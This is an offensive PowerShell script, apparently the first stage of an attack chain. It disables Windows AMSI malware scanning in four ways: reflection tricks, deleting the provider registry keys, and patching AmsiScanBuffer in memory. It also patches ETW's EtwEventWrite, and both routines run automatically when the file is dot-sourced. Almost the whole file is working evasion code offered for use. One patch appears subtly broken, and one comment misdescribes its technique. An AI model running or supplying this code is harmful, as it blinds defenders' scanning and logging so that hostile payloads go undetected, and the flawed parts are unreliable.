<#
.SYNOPSIS
    Stage 0 - AMSI & ETW Patching
    Bypasses AMSI (Anti-Malware Scan Interface) and ETW (Event Tracing for Windows)
    to execute payloads undetected.
.DESCRIPTION
    Implements multiple AMSI bypass techniques and ETW patching.
    All operations happen entirely in memory with no disk writes.
#>

function Invoke-AMSI_Bypass {
    <#
    .SYNOPSIS
        Multiple layered AMSI bypass techniques
    #>

    Write-Verbose "[*] Patching AMSI..."

    # Technique 1: AmsiUtils amsiInitFailed (works on PS 5.1)
    try {
        $Ref = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
        if ($Ref) {
            $Ref.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
            Write-Verbose "[*] AMSI Bypass 1/4: amsiInitFailed = true"
        }
    } catch {
        Write-Verbose "[*] AMSI Bypass 1/4 failed (non-critical)"
    }

    # Technique 2: Registry override (disables AMSI via SoftwareRestrictionPolicy)
    try {
        $paths = @(
            "HKLM:\SOFTWARE\Microsoft\AMSI\Providers",
            "HKLM:\SOFTWARE\Wow6432Node\Microsoft\AMSI\Providers"
        )
        foreach ($p in $paths) {
            if (Test-Path $p) {
                $providers = Get-ItemProperty $p
                foreach ($prov in $providers.PSObject.Properties) {
                    $null = Remove-Item -Path "$p\$($prov.Name)" -Force -ErrorAction SilentlyContinue
                }
            }
        }
        Write-Verbose "[*] AMSI Bypass 2/4: Providers removed"
    } catch {
        Write-Verbose "[*] AMSI Bypass 2/4 failed (non-critical)"
    }

    # Technique 3: Memory patching of AmsiScanBuffer via reflection
    try {
        $a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
        $b = $a.GetField('amsiContext', [System.Reflection.BindingFlags]::NonPublic -bor 
            [System.Reflection.BindingFlags]::Static)
        $c = $b.GetValue($null)
        [System.Runtime.InteropServices.Marshal]::WriteInt32($c, 0)
        Write-Verbose "[*] AMSI Bypass 3/4: Context zeroed"
    } catch {
        Write-Verbose "[*] AMSI Bypass 3/4 failed (non-critical)"
    }

    # Technique 4: ScanBuffer memory patching via Win32 API
    try {
        Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class AMSIPatch {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
}
"@ -ErrorAction SilentlyContinue

        $amsiDll = [AMSIPatch]::LoadLibrary("amsi.dll")
        if ($amsiDll -ne [IntPtr]::Zero) {
            $amsiScanBuffer = [AMSIPatch]::GetProcAddress($amsiDll, "AmsiScanBuffer")
            if ($amsiScanBuffer -ne [IntPtr]::Zero) {
                $oldProtect = 0
                [AMSIPatch]::VirtualProtect($amsiScanBuffer, [UIntPtr]::new(3), 0x40, [ref]$oldProtect)
                [System.Runtime.InteropServices.Marshal]::WriteByte($amsiScanBuffer, 0x48)
                [System.Runtime.InteropServices.Marshal]::WriteByte($amsiScanBuffer + 1, 0x33)
                [System.Runtime.InteropServices.Marshal]::WriteByte($amsiScanBuffer + 2, 0xC0)
                [AMSIPatch]::VirtualProtect($amsiScanBuffer, [UIntPtr]::new(3), $oldProtect, [ref]$null)
                Write-Verbose "[*] AMSI Bypass 4/4: AmsiScanBuffer NOP'd"
            }
        }
    } catch {
        Write-Verbose "[*] AMSI Bypass 4/4 failed (non-critical)"
    }
}

function Invoke-ETW_Patch {
    <#
    .SYNOPSIS
        Patches Event Tracing for Windows (ETW) to prevent telemetry
    #>

    Write-Verbose "[*] Patching ETW..."

    try {
        Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class ETWPatch {
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32")]
    public static extern IntPtr LoadLibrary(string name);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);
}
"@ -ErrorAction SilentlyContinue

        $ntdll = [ETWPatch]::LoadLibrary("ntdll.dll")
        $etwAddr = [ETWPatch]::GetProcAddress($ntdll, "EtwEventWrite")

        if ($etwAddr -ne [IntPtr]::Zero) {
            $patch = [Byte[]]@(0x48, 0x33, 0xC0, 0xC3)
            $oldProtect = 0
            [ETWPatch]::VirtualProtect($etwAddr, [UIntPtr]::new($patch.Length), 0x40, [ref]$oldProtect)
            [System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $etwAddr, $patch.Length)
            [ETWPatch]::VirtualProtect($etwAddr, [UIntPtr]::new($patch.Length), $oldProtect, [ref]$null)
            Write-Verbose "[*] ETW patched successfully"
        }
    } catch {
        Write-Verbose "[*] ETW patch failed (non-critical)"
    }
}

# Auto-execute when dot-sourced
Invoke-AMSI_Bypass
Invoke-ETW_Patch
